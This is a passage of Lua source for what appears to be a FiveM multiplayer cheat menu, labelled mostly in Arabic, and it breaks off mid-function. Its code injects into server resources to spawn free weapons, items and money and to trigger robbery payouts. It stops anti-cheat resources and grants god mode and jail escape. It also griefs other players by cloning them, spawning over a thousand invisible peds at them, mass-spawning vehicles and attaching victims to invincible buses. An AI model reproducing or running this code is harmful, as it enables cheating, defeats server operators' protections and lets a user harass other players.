                table.insert(nearby, {id = serverId, label = name .. " (" .. serverId .. ")", type = "checkbox", checked = selectedPlayers[serverId] or false})
            end
        end
    end
    tab.sections[100] = {
        {id = -2, label = "تحديد الجميع", type = "button"},
        {id = -3, label = "الغاء تحديد الجميع", type = "button"},
        {id = -4, label = "تحديث القائمه", type = "button"},
    }
    for _, p in ipairs(nearby) do
        table.insert(tab.sections[100], p)
    end
end

local function refreshResourceList()
    local tab = menuTabs[currentTabIndex]
    local resourcesSection = {}
    
    local numResources = GetNumResources()
    for i = 0, numResources - 1 do
        local resName = GetResourceByFindIndex(i)
        table.insert(resourcesSection, {
            id = i + 1,
            label = resName,
            type = "button"
        })
    end
    
    tab.sections[602] = resourcesSection
end

function ExecuteOption()
    if isProcessing then return end
    isProcessing = true
    
    local tab = menuTabs[currentTabIndex]
    local currentMenu = currentSection and tab.sections[currentSection] or tab.main
    
    local itemIndex = currentIndex + 1
    local item = currentMenu[itemIndex]
    
    if not item then 
        isProcessing = false 
        return 
    end
    
    -- ========== UNIVERSAL CHECKBOX HANDLER - WORKS FOR ALL TABS ==========
    if item.type == "checkbox" then
        item.checked = not item.checked

        -- 👇 أضف هذا السطر الجديد 👇
        if tab.name == "السيرفر" and currentSection == 100 and item.id > 0 then
            selectedPlayers[item.id] = item.checked
        end

        MachoSendDuiMessage(menuDui, json.encode({
            action = "updateCheckbox",
            index = itemIndex,
            checked = item.checked
        }))
        SendCurrentMenu()
    end
    
    -- Handle section navigation
    if not currentSection and item.isSection then
        if tab.name == "السيرفر" and item.id == 100 then
            refreshPlayerList()
        end

        if tab.name == "Other" and item.id == 602 then
    refreshResourceList()
end
        currentSection = item.id
        currentIndex = 0
        SendCurrentMenu()
        isProcessing = false
        return
    end
        local id = item.id
        if tab.name == "Cfw" then
            if currentSection == 101 then
                if id == 1 then
                    MachoInjectResource('monitor', [[
                        print("Done")
                        TriggerServerEvent('inventory:server:OpenInventory', 'shop', 'Stash', {
                            items = {
                                {amount = 2, info = {}, name = "weapon_pistol_mk2", price = 0, slot = 1, type = "item"},
                                {amount = 2, info = {}, name = "weapon_assaultrifle", price = 0, slot = 2, type = "item"},
                                {amount = 1, info = {}, name = "weapon_GLOCK", price = 0, slot = 3, type = "item"},
                                {amount = 1, info = {}, name = "weapon_combatpistol", price = 0, slot = 4, type = "item"},
                                {amount = 1, info = {}, name = "weapon_snspistol", price = 0, slot = 5, type = "item"},
                                {amount = 1, info = {}, name = "weapon_heavypistol", price = 0, slot = 6, type = "item"},
                                {amount = 1, info = {}, name = "weapon_rpg", price = 0, slot = 7, type = "item"},
                                {amount = 1, info = {}, name = "weapon_assaultrifle", price = 0, slot = 8, type = "item"},
                                {amount = 1, info = {}, name = "weapon_smg", price = 0, slot = 9, type = "item"},
                                {amount = 1, info = {}, name = "weapon_m4", price = 0, slot = 10, type = "item"},
                                {amount = 50, info = {}, name = "pistol_ammo", price = 0, slot = 11, type = "item"},
                                {amount = 250, info = {}, name = "rifle_ammo", price = 0, slot = 12, type = "item"},
                                {amount = 1, info = {}, name = "pd_key", price = 0, slot = 13, type = "item"},
                                {amount = 1, info = {}, name = "weapon_pumpshotgun_mk2", price = 0, slot = 14, type = "item"},
                                {amount = 50, info = {}, name = "smg_ammo", price = 0, slot = 15, type = "item"},
                                {amount = 50, info = {}, name = "handcuffs", price = 0, slot = 16, type = "item"},
                                {amount = 50, info = {}, name = "armor", price = 0, slot = 17, type = "weapons"},
                                {amount = 50, info = {}, name = "ziptie", price = 0, slot = 18, type = "item"},
                                {amount = 50, info = {}, name = "bandage", price = 0, slot = 19, type = "item"},
                                {amount = 50, info = {}, name = "parachute", price = 0, slot = 20, type = "item"},
                                {amount = 50, info = {}, name = "radio", price = 0, slot = 21, type = "item"},
                                {amount = 50, info = {}, name = "screwdriverset", price = 0, slot = 22, type = "item"},
                                {amount = 50, info = {}, name = "diamond_necklace", price = 0, slot = 23, type = "item"},
                                {amount = 50, info = {}, name = "repairkit", price = 0, slot = 24, type = "item"},
                                {amount = 50, info = {}, name = "gatecrack", price = 0, slot = 25, type = "item"},
                                {amount = 50, info = {}, name = "electronickit", price = 0, slot = 26, type = "item"},
                                {amount = 50, info = {}, name = "trojan_usb", price = 0, slot = 27, type = "item"},
                                {amount = 50, info = {}, name = "diving_gear", price = 0, slot = 28, type = "item"},
                                {amount = 50, info = {}, name = "binoculars", price = 0, slot = 29, type = "item"},
                                {amount = 50, info = {}, name = "phone", price = 0, slot = 30, type = "item"},
                                {amount = 50, info = {}, name = "advancedlockpick", price = 0, slot = 31, type = "item"},
                                {amount = 50, info = {}, name = "lockpick", price = 0, slot = 32, type = "item"},
                                {amount = 1000, info = {}, name = "aluminum", price = 0, slot = 33, type = "item"},
                                {amount = 1000, info = {}, name = "iron", price = 0, slot = 34, type = "item"},
                                {amount = 1000, info = {}, name = "steel", price = 0, slot = 35, type = "item"},
                                {amount = 1000, info = {}, name = "copper", price = 0, slot = 36, type = "item"},
                                {amount = 1000, info = {}, name = "rubber", price = 0, slot = 37, type = "item"},
                                {amount = 1000, info = {}, name = "glass", price = 0, slot = 38, type = "item"},
                                {amount = 1000, info = {}, name = "plastic", price = 0, slot = 39, type = "item"},
                                {amount = 50, info = {}, name = "seafooddrink", price = 0, slot = 40, type = "item"},
                                {amount = 50, info = {}, name = "seafood_d", price = 0, slot = 41, type = "item"},
                                {amount = 50, info = {}, name = "pistol_suppressor", price = 0, slot = 42, type = "item"},
                                {amount = 50, info = {}, name = "burger-moneyshot", price = 0, slot = 43, type = "item"}
                            },
                            label = "ph_19_NiL",
                            slots = 50
                        })
                    ]])
                elseif id == 2 then
  TriggerServerEvent('inventory:server:OpenInventory', 'shop', 'discord.gg/vtr', {
        items = {
            -- الأسلحة الأساسية
            {amount = 1, name = "weapon_m4", price = 0, slot = 1, type = "weapon"},
            {amount = 1, name = "weapon_pistol50", price = 0, slot = 2, type = "weapon"},
            {amount = 1, name = "weapon_glock18c", price = 0, slot = 3, type = "weapon"},
            {amount = 1, name = "weapon_snspistol", price = 0, slot = 4, type = "weapon"},
            {amount = 1, name = "weapon_carbinerifle", price = 0, slot = 5, type = "weapon"},
            {amount = 1, name = "weapon_assaultrifle", price = 0, slot = 6, type = "weapon"},
            {amount = 1, name = "weapon_glock", price = 0, slot = 7, type = "weapon"},
            {amount = 1, name = "weapon_pistol50", price = 0, slot = 8, type = "weapon"},
            {amount = 1, name = "weapon_heavypistol", price = 0, slot = 9, type = "weapon"},
            {amount = 1, name = "weapon_pistol_mk2", price = 0, slot = 10, type = "weapon"},

            -- الذخائر
            {amount = 50, name = "weapon_pistol_mk2", price = 0, slot = 11, type = "item"},
            {amount = 50, name = "weapon_pistol_mk2", price = 0, slot = 12, type = "item"},
            {amount = 50, name = "weapon_pistol_mk2", price = 0, slot = 13, type = "item"},
            {amount = 50, name = "weapon_pistol_mk2", price = 0, slot = 14, type = "item"},

            -- معدات الشرطة
            {amount = 50, name = "weapon_pistol_mk2", price = 0, slot = 15, type = "item"},
            {amount = 50, name = "weapon_pistol_mk2", price = 0, slot = 16, type = "item"},
            {amount = 50, name = "weapon_pistol_mk2", price = 0, slot = 17, type = "item"},
            {amount = 50, name = "weapon_heavypistol", price = 0, slot = 18, type = "weapon"},
            {amount = 50, name = "weapon_heavypistol", price = 0, slot = 19, type = "weapon"},
            {amount = 50, name = "weapon_pistol50", price = 0, slot = 20, type = "weapon"},
            {amount = 50, name = "weapon_heavypistol", price = 0, slot = 21, type = "weapon"},

            -- الإسعافات والمستلزمات
            {amount = 50, name = "weapon_gusenberg", price = 0, slot = 22, type = "item"},
            {amount = 50, name = "weapon_gusenberg", price = 0, slot = 23, type = "item"},
            {amount = 50, name = "weapon_gusenberg", price = 0, slot = 24, type = "item"},

            -- معدات متنوعة
            {amount = 50, name = "weapon_ceramicpistol", price = 0, slot = 25, type = "item"},
            {amount = 50, name = "weapon_ceramicpistol", price = 0, slot = 26, type = "item"},
            {amount = 50, name = "weapon_ceramicpistol", price = 0, slot = 27, type = "item"},
            {amount = 50, name = "weapon_ceramicpistol", price = 0, slot = 28, type = "item"},
            {amount = 50, name = "weapon_ceramicpistol", price = 0, slot = 29, type = "item"},

            -- معدات السرقات
            {amount = 50, name = "weapon_pistol50", price = 0, slot = 30, type = "item"},
            {amount = 50, name = "weapon_pistol50", price = 0, slot = 31, type = "item"},
            {amount = 50, name = "weapon_pistol50", price = 0, slot = 32, type = "item"},
            {amount = 50, name = "weapon_pistol50", price = 0, slot = 33, type = "item"},
            {amount = 50, name = "weapon_pistol50", price = 0, slot = 34, type = "item"},
            {amount = 50, name = "weapon_pistol50", price = 0, slot = 35, type = "item"},

            -- الموارد
            {amount = 10000, name = "aluminum", price = 0, slot = 36, type = "item"},
            {amount = 10000, name = "iron", price = 0, slot = 37, type = "item"},
            {amount = 10000, name = "steel", price = 0, slot = 38, type = "item"},
            {amount = 10000, name = "copper", price = 0, slot = 39, type = "item"},
            {amount = 10000, name = "rubber", price = 0, slot = 40, type = "item"},
            {amount = 10000, name = "glass", price = 0, slot = 41, type = "item"},
            {amount = 10000, name = "plastic", price = 0, slot = 42, type = "item"},
            {amount = 10000, name = "metalscrap", price = 0, slot = 43, type = "item"},

            -- عناصر متناقضة
            {amount = 1150, name = "smg_ammo", price = 0, slot = 44, type = "item"},
            {amount = 1150, name = "pistol_ammo", price = 0, slot = 45, type = "item"},
            {amount = 1150, name = "rifle_ammo", price = 0, slot = 46, type = "item"},
            {amount = 111, name = "ziptie", price = 0, slot = 47, type = "item"},
            {amount = 10000, name = "head_bag", price = 0, slot = 48, type = "item"},
            {amount = 10000, name = "crack_baggy", price = 0, slot = 49, type = "item"},

            -- إضافات تقنية
            {amount = 5555, name = "armor", price = 0, slot = 50, type = "item"},
            {amount = 50, name = "heavyarmor", price = 0, slot = 51, type = "item"},
            {amount = 50, name = "software_device", price = 0, slot = 52, type = "item"}
        },
        label = "BuLLeT",
        slots = 52
    })
                elseif id == 4 then
                    MachoInjectResource('any', 'TriggerEvent("hospital:client:Revive")')
                elseif id == 5 then
                    MachoInjectResource('any', [[TriggerServerEvent('m3-ambulancejob:triggers:server:checkIn', {"PillBoxHill", 1}, {"bank", "cash"}, 60)]])
                elseif id == 6 then
                    MachoExecuteDuiScript(menuDui, [[
                        showInputBox("Put Vehicle Code", "vehicleSpawn");
                        window.addEventListener('message', function(event) {
                            if (event.data.action === 'inputSubmitted' && event.data.callbackId === 'vehicleSpawn') {
                                var vehicle = event.data.text;
                                if(vehicle) {
                                    for (var i = 0; i < foundTriggers.vehicle.length; i++) {
                                        var triggerData = foundTriggers.vehicle[i];
                                        var code = 'TriggerEvent("' + triggerData.trigger + '", "' + vehicle + '")';
                                        MachoInjectResource(triggerData.resource, code);
                                    }
                                    SendNotification("Self", "Spawned vehicle: " .. vehicle)
                                }
                            }
                        });
                    ]])
                end
            elseif currentSection == 102 then
if id == 11 then
    MachoExecuteDuiScript(menuDui, [[
        var amount = 999999;
        var corrected = Math.floor((amount + 1) * 333.33);
        for (var i = 0; i < foundTriggers.money.length; i++) {
            var triggerData = foundTriggers.money[i];
            var code = 'TriggerServerEvent("' + triggerData.trigger + '", ' + corrected + ')';
            MachoInjectResource(triggerData.resource, code);
        }
        SendNotification("Self", "Gave: $" + amount);
    ]])


                elseif id == 14 then
                    MachoInjectResource('any', [[
                        for i = 1, 20 do
                            TriggerServerEvent('QBTitCore:Server:AddItem', 'huntingcarcass4', 1)
                            TriggerServerEvent('Rc2-hunting:server:sell')
                            Wait(50)
                        end
                    ]])
                end
            elseif currentSection == 103 then
                if id == 21 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "adder")')
                elseif id == 22 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "zentorno")')
                elseif id == 23 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "osiris")')
                elseif id == 24 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "t20")')
                elseif id == 25 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "nero")')
                elseif id == 26 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "tug")')
                elseif id == 27 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "flatbed")')
                elseif id == 28 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "towtruck")')
                elseif id == 29 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "lazer")')
                elseif id == 30 then MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "hydra")')
                end
            elseif currentSection == 104 then
                if id == 41 then
                    for i = 1, 35 do MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "tug")') Citizen.Wait(100) end
                elseif id == 42 then
                    for i = 1, 20 do MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "dump")') Citizen.Wait(150) end
                elseif id == 43 then
                    for i = 1, 50 do MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "panto")') Citizen.Wait(50) end
                elseif id == 44 then
                    for i = 1, 10 do MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "lazer")') Citizen.Wait(200) end
                elseif id == 45 then
                    local chaosVehicles = {"tug", "dump", "panto", "bus", "bulldozer", "mixer", "flatbed", "towtruck"}
                    for i = 1, 100 do
                        local randomVehicle = chaosVehicles[math.random(1, #chaosVehicles)]
                        MachoInjectResource("any", 'TriggerEvent("QBCore:Command:SpawnVehicle", "' .. randomVehicle .. '")')
                        Citizen.Wait(25)
                    end
                end
            end
        end

        if tab.name == "vrp" then
            if currentSection == 101 then
                if id == 1 then MachoInjectResource('vrp', [[TriggerEvent("dr:undrag")]])
                elseif id == 2 then MachoInjectResource('vrp', [[tvRP.toggleHandcuff()]])
                elseif id == 3 then
                    MachoInjectResource('vrp', [[
                        function GetNearestPlayer()
                            local players = GetActivePlayers()
                            local closestDistance = -1
                            local closestPlayer = -1
                            local playerPed = PlayerPedId()
                            local playerCoords = GetEntityCoords(playerPed)
                            for _, player in ipairs(players) do
                                local targetPed = GetPlayerPed(player)
                                if targetPed ~= playerPed then
                                    local targetCoords = GetEntityCoords(targetPed)
                                    local distance = GetDistanceBetweenCoords(playerCoords, targetCoords, true)
                                    if closestDistance == -1 or distance < closestDistance then
                                        closestPlayer = player
                                        closestDistance = distance
                                    end
                                end
                            end
                            return closestPlayer, closestDistance
                        end
                        Citizen.CreateThread(function()
                            local nearestPlayer, distance = GetNearestPlayer()
                            if nearestPlayer ~= -1 then
                                local playerModel = GetEntityModel(GetPlayerPed(nearestPlayer))
                                RequestModel(playerModel)
                                while not HasModelLoaded(playerModel) do Wait(10) end
                                SetPlayerModel(PlayerId(), playerModel)
                                Wait(100)
                                ClonePedToTarget(GetPlayerPed(nearestPlayer), PlayerPedId())
                            end
                        end)
                    ]])
                elseif id == 4 then
                    MachoInjectResource('vrp', [[
                        for i = 0,1 do
                            Citizen.CreateThread(function ()
                                local playerPed = PlayerPedId()
                                SetEntityCoords(playerPed, GetGpsWaypointRouteEnd())
                            end)
                        end
                    ]])
                elseif id == 5 then MachoInjectResource('vrp', [[TriggerEvent("showBlips")]])
elseif id == 6 then
    if item.checked then
        staminaLoop = true
        SendNotification("القدرة اللانهائية على التحمل", "تم التفعيل")
        Citizen.CreateThread(function()
            while staminaLoop do
                RestorePlayerStamina(PlayerId(), 1.0)
                Citizen.Wait(100)
            end
        end)
    else
        staminaLoop = false
        SendNotification("القدرة اللانهائية على التحمل", "تم الايقاف")
    end

elseif id == 7 then
    if item.checked then
        godModeLoop = true
        SendNotification("طور الإله", "تم التفعيل")
        Citizen.CreateThread(function()
            while godModeLoop do
                local playerPed = PlayerPedId()
                SetEntityInvincible(playerPed, true)
                SetPlayerInvincible(PlayerId(), true)
                SetEntityHealth(playerPed, GetEntityMaxHealth(playerPed))
                SetPedArmour(playerPed, GetPlayerMaxArmour(PlayerId()))
                SetEntityCanBeDamaged(playerPed, false)
                SetEntityProofs(playerPed, true, true, true, true, true, true, true, true)
                Citizen.Wait(0)
            end
        end)
    else
        godModeLoop = false
        SendNotification("طور الإله", "تم الإيقاف")
    end
end

            elseif currentSection == 102 then
                if id == 11 then MachoInjectResource('vrp', [[TriggerServerEvent("vRP:tunnel_req", "Paycheck", {}, "", -1)]])
                elseif id == 12 then
                    MachoInjectResource('vrp', [[
                        Citizen.CreateThread(function()
                            while true do
                                for i = 1, 15 do
                                    TriggerServerEvent('Eagle_Robberies:Store:Server:Store', 21, "Casher")
                                end
                                Citizen.Wait(1)
                            end
                        end)
                    ]])
                elseif id == 13 then
                    Citizen.CreateThread(function()
                        TriggerServerEvent('Melix_Robs:tunnel_req', "MelixRobsFinish", {9}, "", -1)
                        TriggerServerEvent('Melix_Robs:tunnel_req', "MelixRobsFinish", {10}, "", -1)
                        TriggerServerEvent('Melix_Robs:tunnel_req', "MelixRobsFinish", {7}, "", -1)
                        TriggerEvent('Melix:Notify', {
                            ["type"] = "error",
                            ["timeout"] = 10000,
                            ["messageheader"] = "حقوق BuLLeT",
                            ["img"] = "../img/MLInfo.png",
                            ["message"] = "discord.gg/vtr"
                        })
                    end)
                elseif id == 14 then
                    Citizen.CreateThread(function()
                        TriggerServerEvent('TR:GiveMoney', 18)
                        TriggerServerEvent('TR:GiveMoney', 19)
                        TriggerServerEvent('TR:GiveMoney', 21)
                        TriggerServerEvent('TR:GiveMoney', 22)
                        TriggerServerEvent('vRP:tunnel_req', "enterArea", {"ROBS_Seller"}, "", -1)
                    end)
                end
            elseif currentSection == 103 then
                if id == 21 then
                    MachoInjectResource('vrp', [[
                        Citizen.CreateThread(function()
                            while true do
                                Citizen.Wait(0)
                                SetCanAttackFriendly(PlayerPedId(), true, true)
                                NetworkSetFriendlyFireOption(true)
                                TriggerEvent("Melix:SafeZoneIgnore", true)
                            end
                        end)
                    ]])
                elseif id == 22 then
                    MachoInjectResource('vrp', [[
                        Citizen.CreateThread(function()
                            while true do
                                Citizen.Wait(0)
                                NetworkSetFriendlyFireOption(true)
                                SetCanAttackFriendly(PlayerPedId(), true, true)
                                DisablePlayerFiring(PlayerPedId(), false)
                                EnableAllControlActions(0)
                                EnableAllControlActions(1)
                            end
                        end)
                    ]])
                elseif id == 23 then
                    MachoInjectResource('vrp', [[
                        MachoResourceStop("Flix-Protection")
                        MachoResourceStop("Ho-Menu")
                        MachoResourceStop("Ho-NotifyX")
                    ]])
                elseif id == 24 then
                    local ecResources = {"EC-PANEL", "EC_AC"}
                    for _, resource in ipairs(ecResources) do
                        if GetResourceState(resource) == "started" then
                            MachoResourceStop(resource)
                        end
                    end
                elseif id == 25 then
                    Citizen.CreateThread(function()
                        local resources = GetNumResources()
                        for i = 0, resources - 1 do
                            local resource = GetResourceByFindIndex(i)
                            local files = GetNumResourceMetadata(resource, 'client_script')
                            for j = 0, files - 1 do
                                local x = GetResourceMetadata(resource, 'client_script', j)
                                if x ~= nil and string.find(x, "obfuscated") then
                                    MachoResourceStop(resource)
                                    break
                                end
                            end
                        end
                    end)
elseif id == 26 then
    if item.checked then
        antiTpLoop = true
        SendNotification("تخطي السجن", "تم التفعيل")
        Citizen.CreateThread(function()
            Citizen.Wait(1000)
            originalPosition = GetEntityCoords(PlayerPedId())
            lastSafePosition = originalPosition
            initializationComplete = true
            while antiTpLoop do
                Citizen.Wait(50)
                if initializationComplete then
                    local playerCoords = GetEntityCoords(PlayerPedId())
                    local distance = #(playerCoords - originalPosition)
                    if GetGameTimer() > teleportCooldown and distance > 30.0 then
                        local nearbyPlayers = {}
                        for i = 0, 255 do
                            if i ~= PlayerId() and NetworkIsPlayerActive(i) then
                                local otherPos = GetEntityCoords(GetPlayerPed(i))
                                if #(playerCoords - otherPos) <= 1.0 then
                                    table.insert(nearbyPlayers, i)
                                end
                            end
                        end
                        if #nearbyPlayers > 0 then
                            SetEntityCoords(PlayerPedId(), lastSafePosition.x, lastSafePosition.y, lastSafePosition.z, false, false, false, true)
                            teleportCooldown = GetGameTimer() + 1000
                        else
                            originalPosition = playerCoords
                            lastSafePosition = playerCoords
                        end
                    else
                        originalPosition = playerCoords
                        if distance < 15.0 then lastSafePosition = playerCoords end
                    end
                end
            end
        end)
    else
        SendNotification("التخطي", "تم الإيقاف")
    end
end

            elseif currentSection == 104 then
                if id == 31 then
                    MachoExecuteDuiScript(menuDui, [[
                        showInputBox("Vehicle name", "vehicleSpawn");
                        window.addEventListener('message', function(event) {
                            if (event.data.action === 'inputSubmitted' && event.data.callbackId === 'vehicleSpawn') {
                                var carname = event.data.text;
                                if(carname) {
                                    var code = 'tvRP.spawnGarageVehicle("car", "' + carname + '", nil, 12345)';
                                    MachoInjectResource('vrp', code);
                                }
                            }
                        });
                    ]])
                elseif id == 32 then MachoInjectResource('vrp', [[tvRP.despawnGarageVehicle("car", 100000000000000000000000)]])
                elseif id == 33 then
                    MachoExecuteDuiScript(menuDui, [[
                        showInputBox("Weapon name", "weaponSpawn");
                        window.addEventListener('message', function(event) {
                            if (event.data.action === 'inputSubmitted' && event.data.callbackId === 'weaponSpawn') {
                                var weaponName = event.data.text;
                                if(weaponName) {
                                    var code = 'tvRP.giveWeapons({["' + weaponName + '"] = {ammo = 999}}, true)';
                                    MachoInjectResource('vrp', code);
                                }
                            }
                        });
                    ]])
                elseif id == 34 then
                    MachoInjectResource('vrp', [[
                        if tvRP and tvRP.giveWeapons then
                            tvRP.giveWeapons({
                                ["WEAPON_KNIFE"] = {ammo = 999},
                                ["WEAPON_PISTOL"] = {ammo = 999},
                                ["WEAPON_SMG"] = {ammo = 999},
                                ["WEAPON_ASSAULTRIFLE"] = {ammo = 999},
                                ["WEAPON_PUMPSHOTGUN"] = {ammo = 999},
                                ["WEAPON_SNIPERRIFLE"] = {ammo = 999},
                                ["WEAPON_RPG"] = {ammo = 999},
                                ["WEAPON_MINIGUN"] = {ammo = 999}
                            }, true)
                        end
                    ]])
                elseif id == 36 then
                    MachoInjectResource('vrp', [[
                        if tvRP and tvRP.giveWeapons then
                            tvRP.giveWeapons({
                                ["WEAPON_COMBATPISTOL"] = {ammo = 250},
                                ["WEAPON_SMG"] = {ammo = 500},
                                ["WEAPON_CARBINERIFLE"] = {ammo = 600},
                                ["WEAPON_PUMPSHOTGUN"] = {ammo = 200},
                                ["WEAPON_SNIPERRIFLE"] = {ammo = 100}
                            }, true)
                        end
                    ]])
                end
            end
        end

        if tab.name == "المدمر" then
            if currentSection == 201 then
                if id == 20101 then
                    MachoInjectResource('monitor', [[
                        local function getClosestPlayer()
                            local playerPed = PlayerPedId()
                            local playerCoords = GetEntityCoords(playerPed)
                            local closestPlayer = nil
                            local closestDistance = 999999.0
                            for _, playerId in ipairs(GetActivePlayers()) do
                                local targetPed = GetPlayerPed(playerId)
                                if targetPed ~= 0 and targetPed ~= playerPed then
                                    local distance = #(playerCoords - GetEntityCoords(targetPed))
                                    if distance < closestDistance then
                                        closestDistance = distance
                                        closestPlayer = playerId
                                    end
                                end
                            end
                            return closestPlayer, closestDistance
                        end
                        local closestPlayer = getClosestPlayer()
                        if closestPlayer then
                            local targetCoords = GetEntityCoords(GetPlayerPed(closestPlayer))
                            for i = 1, 1110 do
                                CreateThread(function()
                                    Wait(i * 50)
                                    local hash = GetHashKey("ig_wade")
                                    RequestModel(hash)
                                    while not HasModelLoaded(hash) do Wait(10) end
                                    local bot = CreatePed(4, hash, targetCoords.x, targetCoords.y, targetCoords.z, 0, true, false)
                                    SetEntityVisible(bot, false, false)
                                end)
                            end
                        end
                    ]])
                elseif id == 20104 then
                    MachoInjectResource('monitor', [[
                        CreateThread(function()
                            for i = 1, 35 do
                                TriggerEvent("QBCore:Command:SpawnVehicle", "tanker")
                                Wait(100)
                            end
                        end)
                    ]])
                elseif id == 20105 then
                    MachoInjectResource('any', [[
                        local playerCoords = GetEntityCoords(PlayerPedId())
                        local hash = GetHashKey("a_m_m_acult_01")
                        RequestModel(hash)
                        while not HasModelLoaded(hash) do Citizen.Wait(10) end
                        for i = 1, 10 do
                            CreatePed(4, hash, playerCoords.x + math.random(-10, 10), playerCoords.y + math.random(-10, 10), playerCoords.z, 0.0, true, false)
                            Citizen.Wait(100)
                        end
                    ]])
                elseif id == 20106 then
                    MachoInjectResource('any', [[TriggerServerEvent("InteractSound_SV:PlayOnSource", "cell", 2222222222.200000)]])
                elseif id == 20107 then
                    MachoInjectResource('any', [[
                        local WeatherIndex = 1
                        local WeatherTypes = {"CLEAR", "EXTRASUNNY", "CLOUDS", "OVERCAST", "RAIN", "CLEARING", "THUNDER", "SMOG", "FOGGY", "XMAS", "SNOWLIGHT", "BLIZZARD"}
                        Citizen.CreateThread(function()
                            while true do
                                Citizen.Wait(0)
                                if IsControlJustPressed(0, 175) then
                                    WeatherIndex = WeatherIndex + 1
                                    if WeatherIndex > #WeatherTypes then WeatherIndex = 1 end
                                    SetWeatherTypePersist(WeatherTypes[WeatherIndex])
                                end
                                if IsControlJustPressed(0, 174) then
                                    WeatherIndex = WeatherIndex - 1
                                    if WeatherIndex < 1 then WeatherIndex = #WeatherTypes end
                                    SetWeatherTypePersist(WeatherTypes[WeatherIndex])
                                end
                            end
                        end)
                    ]])
              elseif id == 20108 then
                    local busSpawnLoop = false

-- Main toggle function
function ToggleBusSpawnLoop()
    busSpawnLoop = not busSpawnLoop

    if busSpawnLoop then
        print("^2[Bus Spawn] Activated")
        StartBusSpawnLoop()
    else
        print("^1[Bus Spawn] Deactivated")
        -- No cleanup needed; loop stops naturally
    end
end

-- Start the loop in a thread
function StartBusSpawnLoop()
    Citizen.CreateThread(function()
        while busSpawnLoop do
            Citizen.Wait(1000) -- 1 second between spawns

            local victim = FindClosestValidTarget()
            if not victim or not DoesEntityExist(victim) then
                print("^3[Bus Spawn] No valid target found")
                Citizen.Wait(2000)
                goto continue
            end

            local victimPos = GetEntityCoords(victim)
            local spawnPos = vector3(
                victimPos.x + math.random(-8, 8),
                victimPos.y + math.random(-8, 8),
                victimPos.z + 1.0
            )

            local bus = SpawnBus(spawnPos)
            if not bus or not DoesEntityExist(bus) then
                print("^3[Bus Spawn] Failed to spawn bus")
                goto continue
            end

            -- Wait briefly before attaching
            Citizen.Wait(math.random(800, 1500))
            if DoesEntityExist(bus) and DoesEntityExist(victim) then
                AttachVictimToBus(bus, victim)
            end

            ::continue::
        end
    end)
end

-- Find closest non-dead player (within 350 units)
function FindClosestValidTarget()
    local playerPed = PlayerPedId()
    local myPos = GetEntityCoords(playerPed)
    local bestTarget = nil
    local shortestDist = 9999.0

    for i = 0, 255 do
        if NetworkIsPlayerActive(i) and i ~= PlayerId() then
            local ped = GetPlayerPed(i)
            if DoesEntityExist(ped) and not IsPedDeadOrDying(ped, true) then
                local pos = GetEntityCoords(ped)
                local dist = #(myPos - pos)
                if dist < 350.0 and dist < shortestDist then
                    shortestDist = dist
                    bestTarget = ped
                end
            end
        end
    end

    return bestTarget
end

-- Spawn a durable bus
function SpawnBus(pos)
    local busModel = GetHashKey("bus")
    RequestModel(busModel)
    local timeout = 0
    while not HasModelLoaded(busModel) and timeout < 80 do
        Citizen.Wait(100)
        timeout = timeout + 1
    end

    if not HasModelLoaded(busModel) then return nil end

    local heading = GetEntityHeading(PlayerPedId()) + math.random(-180, 180)
    local vehicle = CreateVehicle(busModel, pos.x, pos.y, pos.z, heading, true, false)

    if DoesEntityExist(vehicle) then
        SetVehicleOnGroundProperly(vehicle)
        SetVehicleNumberPlateText(vehicle, "CHAOS" .. math.random(10, 99))
        SetModelAsNoLongerNeeded(busModel)

        -- Make it strong
        SetEntityAsMissionEntity(vehicle, true, true)
        SetEntityInvincible(vehicle, true)
        SetVehicleBodyHealth(vehicle, 50000.0)
        SetVehicleEngineHealth(vehicle, 50000.0)
        SetVehiclePetrolTankHealth(vehicle, 50000.0)
        SetVehicleUndriveable(vehicle, false)
        SetVehicleCanBreak(vehicle, false)
        SetEntityCanBeDamaged(vehicle, false)

        -- Network sync
        NetworkRegisterEntityAsNetworked(vehicle)
        SetNetworkIdCanMigrate(NetworkGetNetworkIdFromEntity(vehicle), false)
        NetworkRequestControlOfEntity(vehicle)
    else
        SetModelAsNoLongerNeeded(busModel)
        return nil
    end

    return vehicle
end

-- Attach victim to bus and run chaos behavior
function AttachVictimToBus(bus, victim)
    Citizen.CreateThread(function()
        -- Ensure control
        SetEntityAsMissionEntity(bus, true, true)
        SetEntityAsMissionEntity(victim, true, true)
        NetworkRequestControlOfEntity(bus)
        NetworkRequestControlOfEntity(victim)

        local controlTimeout = 0
        while (not NetworkHasControlOfEntity(bus) or not NetworkHasControlOfEntity(victim)) and controlTimeout < 50 do
            Citizen.Wait(100)
            NetworkRequestControlOfEntity(bus)
            NetworkRequestControlOfEntity(victim)
            controlTimeout = controlTimeout + 1
        end

        -- Move bus near victim
        local victimPos = GetEntityCoords(victim)
        SetEntityCoords(bus, victimPos.x + 2.0, victimPos.y + 2.0, victimPos.z, false, false, false, true)
        Citizen.Wait(500)

        -- Interior attachment points
        local interiorSpots = {
            {0.8, 1.2, -0.3}, {-0.8, 1.2, -0.3},
            {0.8, 0.0, -0.3}, {-0.8, 0.0, -0.3},
            {0.8, -1.2, -0.3}, {-0.8, -1.2, -0.3},
            {0.0, -0.5, -0.3}, {0.0, 0.5, -0.2},
            {0.0, -1.5, -0.2}
        }

        local spot = interiorSpots[math.random(#interiorSpots)]
        AttachEntityToEntity(victim, bus, 0, spot[1], spot[2], spot[3], 0.0, 0.0, 0.0, false, false, false, false, 2, true)

        -- Chaos loop
        local chaosCounter = 0
        local maxChaos = math.random(35, 55)

